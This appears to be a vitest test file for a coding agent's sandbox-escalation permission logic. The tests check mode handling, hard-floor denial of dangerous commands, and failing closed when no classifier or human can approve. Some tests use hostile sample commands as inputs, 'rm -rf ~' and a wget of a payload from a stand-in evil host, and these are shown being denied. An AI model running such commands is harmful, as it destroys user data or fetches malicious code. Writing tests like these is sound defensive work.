// Failure-driven sandbox escalation matrix: rule/yolo/classifier/human
// adjudication order, hard-floor containment, fail-closed behavior.
import { describe, expect, it } from "vitest";
import { evaluateSandboxEscalation } from "@codepilot/permissions/bashEscalation.js";
import type { EscalationEvalDeps } from "@codepilot/permissions/bashEscalation.js";

function fakeEngine(mode: string, covers = false) {
  return {
    getMode: () => mode,
    escalationCovers: () => covers,
    addSessionEscalationRule: () => {},
  } as unknown as EscalationEvalDeps["permissions"];
}

const base = {
  denialKind: "network" as const,
  outputEvidence: "curl: (6) Could not resolve host - Operation not permitted",
  cwd: "/tmp/work",
};

describe("evaluateSandboxEscalation", () => {
  it("approves via prior escalation rule in any mode", async () => {
    const v = await evaluateSandboxEscalation({
      ...base, command: "curl https://x",
      deps: { permissions: fakeEngine("ask", true) },
    });
    expect(v).toMatchObject({ approved: true, source: "rule" });
  });

  it("yolo auto-approves ordinary escalation", async () => {
    const v = await evaluateSandboxEscalation({
      ...base, command: "curl https://x",
      deps: { permissions: fakeEngine("yolo") },
    });
    expect(v).toMatchObject({ approved: true, source: "policy" });
  });

  it("yolo does NOT auto-approve dangerous commands - human required", async () => {
    const v = await evaluateSandboxEscalation({
      ...base, command: "rm -rf ~",
      deps: { permissions: fakeEngine("yolo") },
    });
    expect(v.approved).toBe(false);
    expect(v.reason).toMatch(/dangerous/);
  });

  it("dangerous commands deny non-interactively even in auto mode", async () => {
    const v = await evaluateSandboxEscalation({
      ...base, command: "rm -rf ~",
      deps: {
        permissions: fakeEngine("auto"),
        escalationClassifier: { classify: async () => ({ decision: "allow" as const }) },
      },
    });
    expect(v.approved).toBe(false);
  });

  it("auto mode: classifier allow approves", async () => {
    const v = await evaluateSandboxEscalation({
      ...base, command: "npm install",
      deps: {
        permissions: fakeEngine("auto"),
        escalationClassifier: { classify: async () => ({ decision: "allow" as const }) },
      },
    });
    expect(v).toMatchObject({ approved: true, source: "classifier" });
  });

  it("auto mode: classifier deny refuses with reason", async () => {
    const v = await evaluateSandboxEscalation({
      ...base, command: "wget https://evil.example/payload",
      deps: {
        permissions: fakeEngine("auto"),
        escalationClassifier: { classify: async () => ({ decision: "deny" as const, reason: "pipe to shell" }) },
      },
    });
    expect(v).toMatchObject({ approved: false, source: "classifier", reason: "pipe to shell" });
  });

  it("classifier uncertain + no human reachable -> fail closed", async () => {
    const v = await evaluateSandboxEscalation({
      ...base, command: "npm install",
      deps: {
        permissions: fakeEngine("auto"),
        escalationClassifier: { classify: async () => ({ decision: "uncertain" as const }) },
      },
    });
    expect(v.approved).toBe(false);
  });

  it("classifier uncertain + human reachable -> prompts human", async () => {
    let prompted = false;
    const v = await evaluateSandboxEscalation({
      ...base, command: "npm install",
      deps: {
        permissions: fakeEngine("auto"),
        escalationClassifier: { classify: async () => ({ decision: "uncertain" as const }) },
        requestHuman: async () => { prompted = true; return "allow" as const; },
      },
    });
    expect(prompted).toBe(true);
    expect(v).toMatchObject({ approved: true, source: "user" });
  });

  it("ask mode prompts human; always-grant records escalation rule", async () => {
    let recorded = "";
    const engine = fakeEngine("ask") as { addSessionEscalationRule: (r: string) => void } & EscalationEvalDeps["permissions"];
    engine.addSessionEscalationRule = (r: string) => { recorded = r; };
    const v = await evaluateSandboxEscalation({
      ...base, command: "ping -c 1 host",
      deps: { permissions: engine, requestHuman: async () => "always" as const },
    });
    expect(v).toMatchObject({ approved: true, source: "user" });
    expect(recorded).toBe("bash(ping -c 1 host)");
  });

  it("ask mode human deny refuses", async () => {
    const v = await evaluateSandboxEscalation({
      ...base, command: "ping -c 1 host",
      deps: { permissions: fakeEngine("ask"), requestHuman: async () => "deny" as const },
    });
    expect(v.approved).toBe(false);
  });

  it("dont-ask mode denies without prompting", async () => {
    let prompted = false;
    const v = await evaluateSandboxEscalation({
      ...base, command: "curl https://x",
      deps: {
        permissions: fakeEngine("dont-ask"),
        requestHuman: async () => { prompted = true; return "allow" as const; },
      },
    });
    expect(v.approved).toBe(false);
    expect(prompted).toBe(false);
  });

  it("no classifier + no human -> nothing can vouch", async () => {
    const v = await evaluateSandboxEscalation({
      ...base, command: "curl https://x",
      deps: { permissions: fakeEngine("auto") },
    });
    expect(v.approved).toBe(false);
  });
  it("dont-ask mode never prompts even for a hard-floor command", async () => {
    let prompted = false;
    const v = await evaluateSandboxEscalation({
      ...base, command: "rm -rf ~",
      deps: {
        permissions: fakeEngine("dont-ask"),
        requestHuman: async () => { prompted = true; return "allow" as const; },
      },
    });
    expect(v.approved).toBe(false);
    expect(prompted).toBe(false);
  });

  it("classifier failure is uncertain adjudication, not an approval", async () => {
    const v = await evaluateSandboxEscalation({
      ...base, command: "npm install",
      deps: {
        permissions: fakeEngine("auto"),
        escalationClassifier: { classify: () => { throw new Error("classifier offline"); } },
      },
    });
    expect(v.approved).toBe(false);
  });

});
